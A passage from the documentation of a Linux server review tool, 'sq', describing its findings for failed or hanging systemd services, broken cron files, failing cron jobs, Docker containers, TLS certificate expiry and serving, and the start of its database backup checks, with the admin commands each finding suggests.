✗ nginx.service failed 20 hours ago: it ended with an error (exit code 1), also after 5 automatic restarts
    A high performance web server and a reverse proxy server
    last output: nginx: [emerg] bind() to 0.0.0.0:80 failed (98: Address already in use)
    the log: sudo journalctl -u nginx.service -n 30 --no-pager
    after fixing the cause: sudo systemctl restart nginx.service
```

- **The reason** comes from the `Result` systemd recorded: an exit code (with its meaning when systemd gave it one: `the program in ExecStart= is missing or can't be run (exit code 203)`), a signal (`it was killed (SIGKILL)`), a crash (`core-dump`), `oom-kill` (`it was killed for lack of memory (sq linux memory)`), a timeout, the watchdog, `start-limit-hit` (`systemd restarted it 5 times in a short time, then gave up`), `resources`, `protocol`.
- **A job of a timer** says so: `backup.service, the job of backup.timer, failed …`, with `run it again: sudo systemctl start backup.service`.
- **A socket or path that failed with its service** (`docker.socket` after `docker.service` failed too often) is not listed on its own: the service's finding says `docker.socket, which starts it on demand, is marked as failed with it`.
- **How serious** depends on the unit:

  | Unit | Level |
  | :--- | :--- |
  | Any service sq doesn't know, and the ones a server needs: `ssh`, `cron`, `docker`, `containerd`, `ufw`, `apparmor`, `logrotate`, `certbot`, `apt-daily`, `apt-daily-upgrade`, `unattended-upgrades`, `systemd-resolved`, `systemd-timesyncd`, `chrony`, `ntpd-rs`, `ntpsec`, `ntp`, `openntpd`, `systemd-journald`, `networking`, `systemd-networkd`, `fail2ban` | `✗`, with what the server misses (`rotates the log files under /var/log: while it fails, they grow without limit`) |
  | Rarely matters for a server: the `*-wait-online` units, `man-db`, `systemd-tmpfiles-clean`, `dpkg-db-backup`, `fwupd-refresh`, Ubuntu's `motd-news` / `apt-news` / `esm-cache` | `⚠` |
  | Needs a console, kernel modules or disks: `getty@`, `serial-getty@`, `console-getty`, `systemd-modules-load`, `systemd-binfmt`, `smartmontools`, `fstrim`, `e2scrub_*` | `⚠` on a machine of its own, `·` inside a container (`expected inside a container, which has no console, kernel modules or disks of its own`) |

- `·` `a unit stays marked as failed until it starts again; to clear the mark of one you no longer need: sudo systemctl reset-failed <unit>`.

**The state of the whole system.** What `systemctl is-system-running` says and what the lists say have to fit together:

| systemd says | Result |
| :--- | :--- |
| `starting`, up to 15 minutes after boot | `·` not checked: `the server is still starting (up 3 min): it waits for cloud-final.service: look again when it is done` |
| `starting`, later than that | `⚠ the system has not finished starting 2 hours after boot: it waits for network-wait.service`, with the services that only start after it, `systemctl list-jobs`, and the log of what hangs |
| `maintenance` | `✗ the system is in rescue or emergency mode: most services are not running`, with `sudo systemctl default` |
| `degraded` without a failed unit in the list, `stopping`, or no answer | `·` not checked, and no `✓` |

**Services that hang.** While a service starts, systemd calls it neither running nor failed. The usual limit is 90 seconds, but many units switch it off (`TimeoutStartSec=infinity`), and then a service can hang there for days:

| Case | Result |
| :--- | :--- |
| Starting for 2 minutes or longer | `⚠ db.service has been starting for 3 min: it runs, but it has not told systemd that it is ready (Type=notify)`, `✗` from 5 minutes on. The text names the step that doesn't end: a command before the start (`ExecStartPre`) or after it (`ExecStartPost`), or a start command that doesn't come back (`Type=forking`). A database can need this long after a crash; its log says so then |
| Stopping for 2 minutes or longer, while systemd still waits | `⚠ redis-server.service has been stopping for 3 min: systemd waits for it as long as it takes (TimeoutStopSec: no limit)`, or `… systemd ends it by force in 56 min (TimeoutStopSec)`, or `… never ends it by force (SendSIGKILL=no)`, with its log and **no** command that kills it: a database can need this long to save its data (Debian gives Redis and Valkey no limit, PostgreSQL an hour, MariaDB 15 minutes and no force), and a `KILL` loses what is not on disk yet |
| The same, and the limit is over | `⚠ app.service has been stopping for 3 min: it does not end when it is told to`, with `sudo systemctl kill -s KILL app.service` |
| The same, after systemd has sent the `KILL` | `⚠ app.service has been stopping for 5 min: systemd has sent it a KILL, and it is still there`: such a process waits for a disk or a network share that does not answer |
| Reading its configuration again (reload) for 2 minutes or longer | `⚠ proxy.service runs, but has been reading its configuration again for 20 min: that hangs` |

A job (`Type=oneshot`) may take hours, so it has a limit of its own: see the scheduled jobs below.

**Restart loops.** systemd counts the automatic restarts of a service (`NRestarts`, for units with `Restart=`):

| Case | Result |
| :--- | :--- |
| Down right now, between two attempts | `✗ app.service keeps crashing: systemd restarted it 233 times and it is down again` (`⚠` below 3 restarts) |
| The same after its first crash, before the first restart | `⚠ app.service just stopped: it ended with an error (exit code 1); systemd starts it again` |
| It ends without an error every time (`Restart=always` for a program that puts itself in the background, or ends when its work is done) | `⚠ app.service keeps ending without an error: systemd started it again 400 times and it is down again` |
| Up, 3 or more restarts, the last one less than an hour ago | `⚠ app.service keeps restarting: systemd restarted it 4 times, the last time 5 min ago` |
| Up, restarted earlier | `· restarted by systemd after they stopped: app (2×, last 2026-12-13 08:18)` |

Console login prompts (`getty@…`) are left out: systemd starts a new one after every logout, by design.

**Unit files.** systemd leaves a unit it cannot read out at boot, with a line in the log. Nothing marks it as failed:

| Case | Result |
| :--- | :--- |
| The file has an error, and something wants the unit | `✗ app.service cannot start: its unit file has an error, so systemd leaves it out`, with `systemd-analyze verify /etc/systemd/system/app.service`. `⚠` when nothing wants it, or while it still runs (`once it stops, it cannot be started again`) |
| The file is gone while the service runs | `⚠ app.service runs, but its unit file is gone: once it stops, or after a reboot, it does not come back` |
| Enabled, but the file is gone (a link under `/etc/systemd/system/*.wants` that leads nowhere) | `⚠ app.service is enabled, but its unit file is gone: nothing starts it at boot`, with `sudo systemctl disable app.service`. `·` when a removed package left the link behind |
| Enabled, but it requires (`Requires=`, `BindsTo=`) a unit that doesn't exist or is masked | `✗ app.service is enabled but cannot start: it requires store.service, which does not exist` |
| The file on disk is newer than what systemd uses | `· unit files changed on disk, but systemd still uses the old ones: app.service`, with `sudo systemctl daemon-reload` (nothing restarts) |

Units that others merely name (`After=`, `Wants=`) and that don't exist are normal on every system, and so is a masked one: neither is reported.

**Enabled, but stopped.** `⚠ nginx.service is enabled but stopped since 2026-12-13 08:18 (20 hours ago): it was stopped by hand, or ended without an error`, with `start it: sudo systemctl start nginx.service` and `no longer needed: sudo systemctl disable nginx.service`. It applies to a service that is enabled at boot, is meant to keep running (`Type=` simple, exec, notify, forking, dbus), ran since boot, and is stopped without an error. "Enabled" includes the services that a program switches on at each boot: the clusters of PostgreSQL (`postgresql@16-main.service`; to keep one off, write `manual` into its `start.conf`). Left out: services a socket, path or timer starts on demand (stopped is their normal state), console prompts, and services that never started because a condition of their unit doesn't hold. A daemon that ended within 60 seconds of starting did so on purpose (irqbalance on a single CPU): `· enabled, but ended on their own right after starting (without an error): irqbalance`.

**Enabled, but never started.** `⚠ app.service is enabled but has not been started since the server booted`: something it requires was missing while the server started (a mount, another service), and systemd then leaves it inactive without marking it as failed; or it was enabled without `--now`. When the unit it needs is among the failed ones, the finding names it. Only once the server has finished starting, for a service that something running would have started (`multi-user.target`), and with the same exceptions as above.

**Services of accounts** (`systemctl --user`): of people, of root, and of service accounts with lingering on (rootless Podman is set up that way):

| Case | Result |
| :--- | :--- |
| A service failed | `✗ api.service of alice failed 3 hours ago: it ended with an error (exit code 1)`, with its last output, the log, and the command for that account: `sudo -u alice env XDG_RUNTIME_DIR=/run/user/1001 systemctl --user restart api.service`. `⚠` for a unit a package brought (most are made for a desktop session) and for a command started once with `systemd-run --user` |
| A service hangs or restarts in a loop | like the system's own services |
| Nothing of that | `✓ no failed services of user accounts (systemctl --user), running: 3 of alice` |
| Not readable: another account's, without root | `·` not checked |
| The account enabled services or timers for itself, but lingering is off | `· what alice enabled with systemctl --user (api.service) only runs while alice is logged in, not after a reboot: lingering is off`, with `sudo loginctl enable-linger alice` |
| Lingering is on, but the account's systemd does not run | `⚠ what alice enabled with systemctl --user (api.service) is down: lingering is on, but the systemd of alice does not run`, with `sudo systemctl start user@1001.service`. When that unit failed, it is in the list of failed units instead |

**Scheduled jobs (systemd timers).**

| Check | Result |
| :--- | :--- |
| An enabled timer that is not running. `enabled` only means "start at boot": a timer enabled without `--now`, or stopped by hand, waits for the next reboot | `⚠ backup.timer is enabled but not running: backup.service does not run before the next reboot`, with `start it: sudo systemctl start backup.timer`. One finding per timer |
| A timer that counts from the last run of its job (`OnUnitActiveSec=6h`), while that job never ran | `⚠ sync.timer has no next run: it counts from the last run of sync.service (OnUnitActiveSec=6h), and that has not run since the server started`, with `sudo systemctl start sync.service` and the line that starts the count after a reboot (`OnBootSec=5min`) |
| A repeating timer whose job has ended but still counts as active (`RemainAfterExit=yes`): systemd plans the next run only when the job is inactive, so it runs once per boot | `⚠ backup.timer has no next run: backup.service still counts as running since its last one (RemainAfterExit=yes), so it is not started again before the next reboot`, with `sudo systemctl restart backup.service` and `sudo systemctl edit --full backup.service` |
| `logrotate.timer` disabled or masked | `⚠ logrotate.timer is switched off (disabled): the log files under /var/log are no longer rotated: they grow without limit`, with `sudo systemctl enable --now logrotate.timer` |
| A job (`Type=oneshot`) that has been running for more than a day | `⚠ backup.service has been running for 3 days: a job like this normally ends (it may hang)`, with the log and `sudo systemctl stop …` |
| Off, as it should be: a condition of the unit keeps it off (`fstrim.timer` in a container), or the service it belongs to doesn't run here (the RAID timers `mdcheck_*` and `mdmonitor-oneshot`, enabled on every Ubuntu server and started by `mdmonitor.service` only where an array exists) | not reported |
| A timer that is done: it had one date, or ran once after boot | not reported |
| Nothing of the above | `✓ 5 timers wait for their next run (next: logrotate in 5 hours)` |

#### cron job files that never run

cron and run-parts pass over a job file they don't like, most of the time without a word: the job looks installed and never runs. sq checks the files in `/etc/cron.d` and `/etc/cron.{hourly,daily,weekly,monthly}`, `/etc/crontab`, and the crontabs of the accounts by the rules of Debian's cron, which are the same from Debian 11 to 13 and Ubuntu 22.04 to 26.04:

| Where | Never runs when | Way out |
| :--- | :--- | :--- |
| `/etc/cron.d`, `/etc/cron.daily`, … | the name has anything but letters, digits, `-` and `_`: `backup.sh`, `backup.cron` | `sudo mv -n …` to a name without the dot |
| `/etc/cron.d`, `/etc/crontab` | the file doesn't belong to root | `sudo chown root:root …` |
| | others than root can change it (mode `0664`, `0666`) | `sudo chmod go-w …` |
| | the file has more than one name (a hard link) | a copy of its own |
| | its last line has no line break at the end (a comment needs none) | `echo \| sudo tee -a … > /dev/null` |
| | a job line names a user who doesn't exist, mostly because the user column was forgotten | `0 3 * * * root /usr/local/bin/backup` |
| | any other line cron can't read: a time out of bounds (`0 25 * * *`) or with a part missing, `@nightly`, no command, a command that goes on in the next line (a `\` at the end joins no lines in a crontab), more than 998 characters, a stray line of text | the finding names the line and what is wrong with it |
| | its lines end the Windows way (CRLF): an empty line is none for cron then, and it ignores the file. Without one it runs the jobs, with the character at the end of the line as a part of the command (`the jobs in … don't run as written`) | `sudo sed -i 's/\r$//' …` |
| | an invisible mark in front of the first line (a byte order mark, as some editors write it). When that line is a setting (`SHELL=/bin/bash`), cron runs the jobs without it (`don't run as written`) | `sudo sed -i '1s/^\xef\xbb\xbf//' …` |
| `/var/spool/cron/crontabs` | the crontab belongs to another account, has another mode than `600`, is a link, or has more than one name: mostly a file that was copied there by hand, from a backup or another server | `sudo crontab -u alice /var/spool/cron/crontabs/alice` puts it there the right way |
| | there is no account of that name; or a line cron can't read, as above | `sudo crontab -u alice -e` |
| `/etc/cron.daily`, … | it isn't executable | `sudo chmod +x …` |
| | its first line doesn't name the program that runs it (`#!/bin/sh`), or ends the Windows way (CRLF) | the first line; `sudo sed -i 's/\r$//' …` |

**One wrong line is enough:** cron then ignores the whole file, all the other jobs in it included. sq reads each line the way cron does, and names the first one that is wrong by its number, never by its text (a command can hold a password).

**A time can be fine for cron and still never come.** Nothing says so, not even `crontab -e`, and the other jobs of the file run. sq works out the values each part of the time stands for, the way cron does:

| Time | Result |
| :--- | :--- |
| A range that goes backwards: `0 22-6 * * *`, `0 3 * * sat-sun`, `0 3 1 nov-feb *`. cron counts from 22 up to 6, and that is nothing | `⚠ a job in /etc/cron.d/backup never runs: the hour in line 3 goes backwards (22-6), and that is no hour at all for cron`, with `write 22-23,0-6 instead of 22-6` (`sat,sun` for `sat-sun`) |
| The same, with something else left of the time: `0 22-6,12 * * *` | `⚠ a job in … runs less often than it is written: …` |
| A day that none of its months has: `0 3 31 4 *`, `0 3 30 2 *` | `⚠ a job in … never runs: line 2 asks for a day that its months don't have (like February 30)`. February 29 is one that comes |

In cron, a day of the month **and** a weekday mean "one of the two is enough", unless one of them starts with `*`: so `0 3 31 2 1` runs on Mondays in February, and is not reported.

Each file is a finding of its own: `⚠ the jobs in /etc/cron.d/backup.cron never run: cron skips a file whose name has more than letters, digits, - and _`. The reviews of [certificates](#15-topic-certs-tls-certificates-review-only) and [backups](#16-topic-backup-databases-and-what-backs-them-up) don't count a job that never runs. Not reported: files that are set aside on purpose (`.placeholder`, `*.bak`, `*~`, `*.dpkg-old`, `*.disabled`, …), files without a job line, and scripts of a package. A file or folder only root can read is reported as not checked without root. With `cron -l` other names count in `/etc/cron.d` too. cronie has rules of its own, so its files are not judged.

#### cron jobs that fail

**Debian's cron does not record a job that fails.** With its default options it logs that a job started, and nothing about how it ended. What the job printed is mailed to its user when a mail server is installed, and thrown away otherwise. So a backup script can fail every night without a trace.

cron logs failures when its `-L` option includes 4. `/etc/default/cron` documents it:

```bash
# /etc/default/cron
# 5 = 1 (log the start of each job, the default) + 4 (log the jobs that end with an error)
EXTRA_OPTS="-L 5"
```

then `sudo systemctl restart cron`. From then on the journal holds, for every failed run:

```text
… CRON[1712]: (root) CMD (/usr/local/bin/backup.sh)
… CRON[1704]: (CRON) error (grandchild #1712 failed with exit status 3)
```

sq reads cron's own lines (`journalctl -t CRON SYSLOG_FACILITY=9 _UID=0`: any account can write a line that looks like one of cron's, but not as root; and only since the running cron was started, so runs an earlier cron logged without the option don't look fine) and pairs each error with its job: the error names the job's process id after `grandchild #`, which is the id in brackets on the job's `CMD` line.

| Case | Result |
| :--- | :--- |
| cron is not installed | `⚠ cron is not installed, so nothing starts the jobs in /etc/cron.d/backup` (minimal images come without it), with the command to install it. Nothing when no job waits for it |
| cron is installed but not running | `⚠ cron is installed but not running: its jobs do not run (3 entries in /etc/crontab and /etc/cron.d, 1 user crontab(s))`, with `sudo systemctl enable --now cron`. `·` when it is disabled and no user has a crontab: switched off on purpose |
| Failures are logged, no job failed | `✓ cron runs (…): no job failed on its last run`. The answer says how far back it reaches when that is short: `no job failed since cron was started 3 hours ago` while cron runs for less than a day, and `(cron's log was read from 2026-12-10 03:00 on)` when the journal begins later than this cron was started, or cron wrote more than the 20,000 lines sq reads (a job every minute writes about 1,500 a day) |
| Failures are logged, but the journal has no line of a job since cron was started two hours ago or earlier | `·` not checked: the journal was cleared, or it lies in memory and the server restarted |
| Failures are logged, a job's last run failed | `⚠ a cron job of root failed on its last 3 runs (the latest 2026-12-13 03:00, exit status 1): backup.sh`, one finding per job, with the command that finds its line (`sudo grep -rn backup.sh /etc/crontab …`). Only the name of the program is shown, never the command: it can hold a password (`mysqldump -p…`), and [`watch`](#18-topic-watch-the-review-by-itself) sends findings to other places. A job that failed earlier and ran fine since is not reported. `exit status 137` reads `exit status 137, killed by SIGKILL` (the shell reports a signal as 128 + its number) |
| Failures are logged, but the journal needs root | `·` not checked: `cron runs (…); whether its jobs fail is in the journal, which needs root` |
| Failures are not logged (the default) | `✓ cron runs (…)`. When there are jobs of your own (a user crontab, or a file no package owns in `/etc/cron.d` or `/etc/cron.{hourly,daily,weekly,monthly}`), also `· cron does not record whether a job fails (its default): your own jobs (2 crontab file(s)) can fail unnoticed`, with the `EXTRA_OPTS` line above |

- **Not a failure:** exit status 1 of a job that begins with a test (`test -x /usr/bin/certbot -a \! -d /run/systemd/system && …`, `[ … ]`, `command -v …`). Several of Debian's own jobs are written that way and end with 1 whenever the test says no.
- The option comes from the running daemon's command line (`/proc/<pid>/cmdline`), or from `EXTRA_OPTS` in `/etc/default/cron`. It needs both 1 and 4: with `-L 4` alone cron logs that a job failed, but not which job the process id was, so sq makes no claim and says `cron logs that a job failed, but not which job it was (-L 4)`.
- A process id is used again after a while: an error is paired with the latest job that started under that id, never with a job that had it earlier. `[1712]` in front of a command counts as its id only where cron writes it there (8 in `-L`): else an account could give its own job the id of another one. cronie (`cronie.service`, `crond.service`) counts as cron, but has no such option: only "runs" / "does not run" is reported there.
- To keep what a job prints, end its line with `>> /var/log/NAME.log 2>&1`.

**Containers** (when Docker is installed):

| Case | Result |
| :--- | :--- |
| `restarting` | `✗ container app keeps crashing: Docker restarted it 12 time(s), exit code 1`, with `the log: sudo docker logs --tail 30 app` |
| Running, 3 or more restarts, the last start less than an hour ago | `⚠ container app keeps restarting: Docker restarted it 4 times, the last time 5 min ago` |
| Running, restarted earlier | `· restarted by Docker after they stopped: app (2×)` |
| Running, health check `unhealthy` | `⚠ container app runs, but its health check fails: the app inside does not answer the way it should`, with `docker inspect --format '{{json .State.Health}}' app` |
| Never started: the first start failed (state `created` with an error), and it has a restart policy or belongs to a compose project | `⚠ container api never started (made 10 min ago): exec: "/app/server": stat /app/server: no such file or directory`. The restart policy doesn't help here: Docker applies it only after a start that worked. `·` for a container tried once by hand |
| Never started, for more than 10 minutes, although other containers of its compose project run | `⚠ container worker never started (made 20 min ago), although the other containers of its compose project run`: often a container it waits for (`depends_on`) didn't become healthy. `docker compose up -d --no-recreate worker` waits for it again, and leaves the containers that are there as they are |
| Stopped with an error in the last 7 days: killed for lack of memory, or an exit code other than 0, 137 and 143 (those are what `docker stop` and a shutdown leave behind) | `⚠ container job stopped with an error 2 hours ago: exit code 7; it has no restart policy, so it stays down`, with the log, `docker start`, and `docker rm` |
| Stopped with an error longer ago | `· stopped with an error more than 7 days ago: …`: leftovers, not news. Still `⚠` when it is meant to run: its restart policy (`on-failure`) gave up, or other containers of its compose project run |
| Paused | `·` with `docker unpause` |
| `docker.service` enabled, but stopped | `⚠ docker.service is enabled but stopped since …: no container runs` |
| The states need root or the docker group | `·` not checked |
| None of the above | `✓ 4 container(s) running, none crashing or unhealthy` (`· no container is running (4 stopped)`) |

Stopped or never started containers that something else than Docker's restart policy starts are left out: tasks of a Swarm, containers of Kubernetes, `docker compose run` and `docker run -it`. Starting one of them again could run its job (a migration, a restore) a second time.

Exit codes are explained where they have a meaning: 125 (Docker could not start it), 126 / 127 (the command cannot be run / was not found), 134 (SIGABRT), 137 (SIGKILL), 139 (SIGSEGV), 143 (SIGTERM). Findings are sorted worst first.

**Services a VPS does not need.** Only while they run:

| Service | Why | Left out when |
| :--- | :--- | :--- |
| `exim4` | the mail server Debian installs by default, set up for mail inside this server only: nothing here can send mail to the outside through it | it is configured to send mail (`dc_eximconfig_configtype` is not `local`) |
| `rpcbind` | the port mapper for NFS file shares; it is misused to amplify attack traffic | NFS is in use: a mount, an `/etc/fstab` line, or a running NFS server |
| `avahi-daemon` | announces this machine on the local network (zeroconf): made for desktops and home networks | |
| `cups` | the printing service: a server has no printer | |
| `ModemManager` | manages mobile broadband modems: a server has none | |

- `⚠ rpcbind listens for other machines (port 111): …` when the service listens on an address other machines can reach (a socket systemd holds for it counts by its port), with `switch it off: sudo systemctl disable --now rpcbind.service rpcbind.socket`. The command names every unit of it that runs or is enabled, including the socket that would start it again.
- `·` otherwise (`exim4 runs: …`, always: it listens on this server only), with `if nothing here uses it, switch it off: …`.

---

## 15. Topic: `certs` (TLS certificates, review only)

The day a certificate ends is known for months, and it still takes sites down: the renewal stopped working and nobody saw it, or it worked and the web server was never told to load the new file. This topic compares what is on disk with what the ports of this server really serve. It changes nothing: `show` and `review` only.

**How it is read:**

| Where | What sq reads |
| :--- | :--- |
| Let's Encrypt | `/etc/letsencrypt/live/*/fullchain.pem` |
| nginx (also OpenResty), Apache, HAProxy, Postfix, Dovecot, while they run | The certificates their configuration names (`ssl_certificate`, `SSLCertificateFile`, `crt` incl. folders and `crt-list` files, `smtpd_tls_cert_file` / `smtpd_tls_chain_files`, the tables of `tls_server_sni_maps`, `ssl_cert` / `ssl_server_cert_file`), and the host names. In Postfix's `main.cf` the last of two lines for the same setting counts, and with `smtpd_tls_chain_files` the older settings don't, as in Postfix itself. Includes are followed, also those with patterns. The configuration is the one the program was started with (`nginx -c` / `-p`, `apache2 -f` / `-d`, `haproxy -f`), else the one in the usual places |
| Caddy, Traefik, Apache's `mod_md`, which order their certificates themselves | Their own storage. The ports are asked for each of them, until 30 days after its end: a program goes on serving one that it could not renew. One that no port shows any more belongs to a site that is gone: it is listed, but not reviewed |
| The same programs in a running container | The same files, through `/proc/<pid>/root`. Nothing is started inside the container. A link in there is followed inside the container, never to a file of this server |

Files are read as root (Let's Encrypt's folder is closed to everybody else), and the root shell prints only the certificates of a file, never a private key. sq reads the dates in a certificate itself, so this part needs no `openssl`. A configuration can't take more than its share, whoever wrote it: at most 2,000 files are read (256 KB of each, 16 MB in all, for 30 seconds), and 8 MB of configuration and 5,000 sites are looked at. What is left out is reported as not checked. So is what sq can't know: a second instance of a program with a configuration of its own, a program whose configuration is in none of the places above, a certificate with a variable in its path (`/etc/letsencrypt/live/$ssl_server_name/fullchain.pem`), and names that Postfix looks up in a database.

**What is really served:** sq connects to the listening ports of this server, from this server (`timeout 5 openssl s_client`), and compares the certificate that comes back with the files. **Nothing goes to the internet.** It is a look, not a scan: 4 questions at a time, at most 20 ports, 120 questions and 10 seconds. Certificates that run out soon are asked for first, then the ones that were renewed last: those are the ones a program may not have loaded yet.

**A certificate of certbot that nothing seems to use** may belong to a program that sq has no reader for, or that has its configuration somewhere else. So before sq calls it unused, it asks every port that speaks TLS for each of its names, also when it has run out (with 10 more seconds, and what is left of the 120 questions).

| Program | Which ports are asked |
| :--- | :--- |
| nginx, Apache, HAProxy | The ports their configuration names for TLS, once per certificate, with a host name of that site (SNI). A site that listens on certain addresses is asked at one of those. Where a site has `127.0.0.1` for itself, the program shows only that one there: the others are asked at another address of this server. For a wildcard (`*.example.com`) the made-up name `sq+check.example.com`: no authority gives out a certificate for a name with a `+`, so no program tries to order one. `show` and the findings call it `*.example.com` |
| Mail servers | 465, 993, 995, and 25, 110, 143, 587 through `STARTTLS` (not when they listen only for this machine: nobody looks at that certificate) |
| Any other program, also in a container | The usual TLS ports (443, 636, 853, 4443, 5061, 5349, 5671, 6443, 8443, 8883, 9443, 10443, …), also when only this server reaches them. Another port only when other machines reach it and the program is known; a port that speaks no TLS may log one bad request |
| `sshd`, databases, DNS and file servers, tunnels (`autossh`, `cloudflared`, …) | Never: they count a failed connection against the address, or pass the question on to another machine |

**How long is long enough** is a share of the certificate's life, because Let's Encrypt also gives out short ones:

| Certificate made for | `⚠` | `✗` |
| :--- | :--- | :--- |
| 90 days or more | less than 21 days left | less than 7 days left |
| 45 days | less than 10½ days | less than 3½ days |
| 6 days | its last day and a half | its last 12 hours |

certbot renews 30 days before the end of a 90-day certificate. At 21 days it has failed for more than a week.

**`show`:** `on disk` (each certificate: until when, who issued it, who uses it, the files), `served` (port, program, the name sq asked for, the certificate that came back, in yellow `an old certificate`, one `of another site`, or `refused, although its certificate is on disk`), and `renewal (certbot)`: what starts it, and how the last run ended.

**`review`:**

| Check | Result |
| :--- | :--- |
| A certificate that a port serves or a configuration names has run out, or is about to | `✗` / `⚠ example.com: the certificate runs out in 9 days (2027-01-03), served by port 443 (nginx): certbot should have renewed it by now`, with the reason of the last failed renewal from certbot's log. Fix: `certbot renew --cert-name example.com`; the log of the program for Caddy and Traefik; for any other certificate, who issued it |
| The same for a certificate that nothing here uses | `⚠` at most, with the command that renews it, and `certbot delete --cert-name …` in the details in case the site is gone. The second one only when every port answered for each of its names and every configuration could be read, else the details say that sq could not look everywhere: a web server whose certificate is deleted does not start again. sq can't tell for a database, a chat or an FTP server (PostgreSQL, XMPP) |
| A certificate in the storage of Caddy, Traefik or `mod_md` that could not be asked for (no `openssl`, too many sites) | judged by its date, `⚠` at most |
| **Renewed on disk, but a port still serves the old one** | `✗` / `⚠ port 443 (nginx) still serves the old certificate of shop.example.com, which runs out in 5 days (…): the renewed one is on disk (until …), but nginx has not loaded it`. Fix: the reload command (`systemctl reload nginx.service`, `docker exec web nginx -s reload`; a restart only where there is no reload). The details say how to have certbot do it after every renewal (`renewal-hooks/deploy/`). `·` during the first day, while the old one is still good: some servers reload once a night |
| **A port shows the certificate of another site**, or none, although its configuration names one for that host name: a site was added and nginx, Apache or HAProxy never loaded it, or the reload failed | `⚠ port 443 (nginx) shows the certificate of a.example.com to visitors of b.example.com and 1 more: they get a security warning`, or `… refuses visitors of b.example.com, although their certificate is on disk`. Fix: the reload command; the details name the one that says what is wrong with the configuration (`nginx -t`). A port with several addresses is asked at each of them first |
| Traefik shows its own certificate (`TRAEFIK DEFAULT CERT`) for every name in its storage | `⚠ port 443 (container traefik) shows Traefik's own certificate to visitors of …, not the ones in its storage`: mostly `acme.json` has other rights than `600`, or the resolver has another name now. Fix: its log |
| Let's Encrypt certificates that nothing renews: no certbot timer, and no cron job, timer, service or container calls certbot (or `acme.sh`, `dehydrated`, `getssl`, `lego`), not even through a script (jobs that sq did not get to the end of are named). A job that only saves or cleans up a folder with such a name (`tar czf … /etc/letsencrypt`, `find /var/log/letsencrypt … -delete`) calls none of them | `⚠`, with `systemctl enable --now certbot.timer` when that timer is only switched off, or with the cron file that would do it but is never started, and why (a dot in its name, not executable, a line that makes cron ignore the whole file, a time that never comes, no cron on this server). Not when certbot's log has regular runs up to now: then something sq can't see starts it (a control panel, another server) |
| The last `certbot renew` failed for a certificate that is still good | `⚠ example.com: certbot could not renew the certificate (last try 2026-12-24 01:53; it is valid until …)` with the reason, fix: `certbot renew --dry-run --cert-name example.com`. Runs with `--dry-run` or `--staging` don't count, and a run for one certificate only (`--cert-name`) says nothing about the others. For one that was ordered by hand (`certbot --manual`), certbot can't do it: `order it again before 2027-01-21` |
| A certificate that is not valid yet | `⚠`: is the clock right? (`sq linux time`) |
| Self-signed on a port | `·`; `⚠` when it has run out on a port that other machines reach. The one a package made for itself and no port shows is not mentioned |
| A port that speaks TLS only with somebody who asks for the right host name, which sq does not know | `·` |
| systemd says that the last run of certbot failed, and certbot's log does not say for which certificate | `✗` the same finding as the failed unit in [`services`](#14-topic-services-review-only), shown once |
| All of them good for long enough; the ports serve what is on disk (only where every answer shows a certificate that is meant for that name); certbot renews by itself | `✓` |
| No certificate anywhere, or some on disk that no port shows | one `·` line |
| Not checked: `openssl` or `ss` missing (with the command to install it), a web or mail port that gave no answer in TLS (one that expects the PROXY protocol of a load balancer gives none), ports and sites left out by the limits above (`port 443 (nginx): 20 more sites were not asked for the certificate …`), a configuration that is larger than what sq reads or that it can't find or understand completely (see above), a renewal that something starts but whose last run in certbot's log is more than 35 days old, no root | `·` |

Without root, sq can't see Let's Encrypt's folder, the crontabs and most programs behind a port. It says so instead of drawing conclusions from what is missing.

---

## 16. Topic: `backup` (databases, and what backs them up)

A database that nobody backs up looks exactly like one that is backed up, until the day it is needed. The same goes for a backup job that stopped working in spring. This topic finds the databases of this server, looks for anything that backs them up, and watches the files that the backups write.

**What sq can and can't see.** It sees jobs that start on this server, and the files you name. It can't see a backup that another machine fetches, the snapshots of the provider, or whether a backup can be restored: **try that once in a while.** sq never reads what is in a database. Of a backup it reads the name, the size and the date, and it searches a dump for the lines that a dump begins and ends with, to see that it is complete; it shows nothing of what is in it. Command lines are searched, but never printed (there may be a password in them): only the name of the program is shown.

**A wrong `✓` is worse than a missing one.** So a `✓` needs proof, and where sq is not sure it says `·` and why.

### `sq linux backup` / `show`

- **Databases** that run on this server or in a container: name, kind, where the data is, and what backs it up.

  | Kind | Found by its process |
  | :--- | :--- |
  | PostgreSQL | `postgres`. A second cluster next to `main` gets its own name (`postgres-reports`) |
  | MySQL, MariaDB | `mysqld`, `mariadbd` |
  | MongoDB | `mongod` |
  | Redis, Valkey, KeyDB | Listed, but only the owner knows whether it is more than a cache |

  In a container the name of the container is the name of the database. The data is `volume shop_pgdata`, `a volume without a name`, a folder of this server, or `inside the container`. A database that is gone anyway when its container stops (`docker run --rm` without a place for the data, a `tmpfs`) needs no backup. SQLite files are out of scope.
- **Jobs that look like a backup:** what starts them, the program they call, and how the last run ended when systemd knows it (a timer's service), or that it runs right now.

  | Where | What counts |
  | :--- | :--- |
  | crontabs, `/etc/cron.*`, systemd timers and services (also those of an account) | A known backup program: `pg_dump`, `pg_basebackup`, `pgbackrest`, `barman`, `wal-g`, `mysqldump`, `mariadb-dump`, `mydumper`, `mysqlsh` (`dump-instance`), `mariabackup`, `xtrabackup`, `mongodump`, `redis-cli --rdb`, `wp db export`, `restic`, `borg`, `borgmatic`, `duplicity`, `kopia`, `rclone copy/sync`, `rsync` to another machine, `tar` of a data folder, … Or a name with `backup` in it. The scripts they start are searched too, two levels deep |
  | Containers | The same, plus the name and the image (`postgres-backup-local`) |
  | PostgreSQL | `archive_command`, while it is in use |

  Debian's own copies of its package and account lists are left out. `find /srv/backup -mtime +30 -delete` only cleans up, so it is no backup.

  A run that systemd left out is shown too (`2026-12-23 03:10 ok, 2026-12-24 03:10 skipped`): the timer went off, but a condition of the unit was not met (`ConditionPathIsMountPoint=/mnt/usb`).

  sq reads these scripts the way a shell does, without running anything: variables (what is exported reaches the programs, the rest does not), `cd`, `$(dirname "$0")`, functions, `if`, loops, `set -e`, `pipefail`, `trap … ERR` and `trap … EXIT`, and results that are kept for later (`rc=$?`, `failed=1`). At most 200 files for one job and 2,000 in all: a job it did not get to the end of is named as not read.

  A script for `sh` (`#!/bin/sh`, a line of a crontab) runs in `dash` on Debian and Ubuntu, so sq reads it the way `dash` does. What only bash knows does something else there: `[[ $? -eq 0 ]] || exit 1` stops the script every time, `[[ $? -ne 0 ]] && exit 1` never does, and `trap … ERR`, `cmd &> log`, `failed+=1` or `function save {` don't do what they say.

